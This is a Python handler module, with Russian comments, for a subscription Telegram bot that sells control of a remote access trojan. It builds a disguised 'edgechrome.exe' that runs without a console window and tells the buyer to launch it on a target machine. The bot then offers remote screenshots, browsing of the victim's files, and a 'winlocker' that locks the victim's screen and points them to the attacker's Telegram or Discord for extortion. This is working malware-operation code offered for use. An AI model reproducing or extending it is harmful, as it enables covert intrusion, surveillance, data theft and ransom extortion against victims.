# handlers/ratnik.py – основной модуль управления ратниками
from aiogram import Router, types, F
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import Message, CallbackQuery, FSInputFile
from utils.db import DB
from utils.ratnik_server import ratnik_server_instance  # глобальный экземпляр
import os
import subprocess

router = Router()
db = DB()

class RatnikStates(StatesGroup):
    choosing_machine = State()
    waiting_winlocker_data = State()

async def start_ratnik(message: types.Message, user_id: int):
    if not db.is_premium(user_id):
        await message.answer("Доступно только по подписке.")
        return
    # Получить список активных машин
    machines = ratnik_server_instance.get_machines()
    if not machines:
        await message.answer("Нет активных ратников. Сначала сгенерируйте и запустите EXE на целевой машине.")
        return
    kb = InlineKeyboardMarkup(inline_keyboard=[])
    for machine_id in machines:
        kb.inline_keyboard.append([InlineKeyboardButton(text=machine_id, callback_data=f"ratnik_machine_{machine_id}")])
    kb.inline_keyboard.append([InlineKeyboardButton(text="🧨 Build (создать EXE)", callback_data="ratnik_build")])
    kb.inline_keyboard.append([InlineKeyboardButton(text="◀ Назад", callback_data="back_to_main")])
    await message.answer("Выберите машину для управления или создайте новый EXE:", reply_markup=kb)

@router.callback_query(F.data.startswith("ratnik_machine_"))
async def cb_machine(callback: CallbackQuery):
    machine_id = callback.data.split("_")[-1]
    # Показываем меню действий для этой машины
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🥽 Скриншот", callback_data=f"ratnik_cmd_{machine_id}_screenshot")],
        [InlineKeyboardButton(text="🧥 Просмотр файлов", callback_data=f"ratnik_cmd_{machine_id}_files")],
        [InlineKeyboardButton(text="🥼 Winlocker", callback_data=f"ratnik_cmd_{machine_id}_winlocker")],
        [InlineKeyboardButton(text="🎭 Удалить вирус", callback_data=f"ratnik_cmd_{machine_id}_uninstall")],
        [InlineKeyboardButton(text="◀ Назад", callback_data="ratnik")]
    ])
    await callback.message.edit_text(f"Управление машиной: {machine_id}", reply_markup=kb)

@router.callback_query(F.data.startswith("ratnik_cmd_"))
async def cb_command(callback: CallbackQuery, state: FSMContext):
    parts = callback.data.split("_")
    machine_id = parts[2]
    command = parts[3]
    if command == "screenshot":
        # Отправить команду на сервер
        result = await ratnik_server_instance.send_command(machine_id, "screenshot")
        if result and result.startswith("data:image/png;base64,"):
            # Отправить изображение
            import base64
            img_data = base64.b64decode(result.split(",")[1])
            await callback.message.answer_photo(types.BufferedInputFile(img_data, filename="screenshot.png"))
        else:
            await callback.message.answer(f"Результат: {result}")
    elif command == "files":
        await callback.message.answer("Введите путь к папке или диску для просмотра (например, C:\\ или D:\\Documents):")
        # Сохраняем состояние, чтобы потом получить путь
        await state.set_state("waiting_files_path")
        await state.update_data(machine_id=machine_id)
    elif command == "winlocker":
        await callback.message.answer("Введите ваш @username или Discord, а затем через пробел укажите платформу (telegram или discord). Например: @myusername telegram")
        await state.set_state(RatnikStates.waiting_winlocker_data)
        await state.update_data(machine_id=machine_id)
    elif command == "uninstall":
        result = await ratnik_server_instance.send_command(machine_id, "uninstall")
        await callback.message.answer(f"Результат удаления: {result}")
    await callback.answer()

@router.callback_query(F.data == "ratnik_build")
async def cb_build(callback: CallbackQuery):
    # Компиляция EXE из ratnik_client.py
    # Путь к скрипту
    script_path = "utils/ratnik_client.py"
    build_dir = "ratnik_build"
    os.makedirs(build_dir, exist_ok=True)
    # Запуск PyInstaller
    cmd = f"pyinstaller --onefile --noconsole --name=edgechrome --distpath {build_dir} {script_path}"
    process = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    stdout, stderr = process.communicate()
    if process.returncode != 0:
        await callback.message.answer(f"Ошибка сборки: {stderr.decode()}")
        return
    exe_path = os.path.join(build_dir, "edgechrome.exe")
    if os.path.exists(exe_path):
        await callback.message.answer_document(FSInputFile(exe_path), caption="Ваш EXE-файл готов. Запустите на целевой машине.")
    else:
        await callback.message.answer("Файл не найден после сборки.")
    await callback.answer()

# Обработка ввода пути для просмотра файлов
@router.message(StateFilter("waiting_files_path"))
async def process_files_path(message: Message, state: FSMContext):
    data = await state.get_data()
    machine_id = data.get("machine_id")
    path = message.text.strip()
    result = await ratnik_server_instance.send_command(machine_id, f"list_files {path}")
    await message.answer(result)
    await state.clear()

# Обработка ввода для винлокера
@router.message(RatnikStates.waiting_winlocker_data)
async def process_winlocker(message: Message, state: FSMContext):
    data = await state.get_data()
    machine_id = data.get("machine_id")
    parts = message.text.strip().split()
    if len(parts) < 2:
        await message.answer("Введите юзернейм и платформу через пробел.")
        return
    username = parts[0]
    platform = parts[1].lower()
    if platform not in ["telegram", "discord"]:
        await message.answer("Платформа должна быть telegram или discord.")
        return
    # Отправляем команду
    cmd = f"winlocker {username} {platform}"
    result = await ratnik_server_instance.send_command(machine_id, cmd)
    await message.answer(f"Winlocker активирован. {result}")
    await state.clear()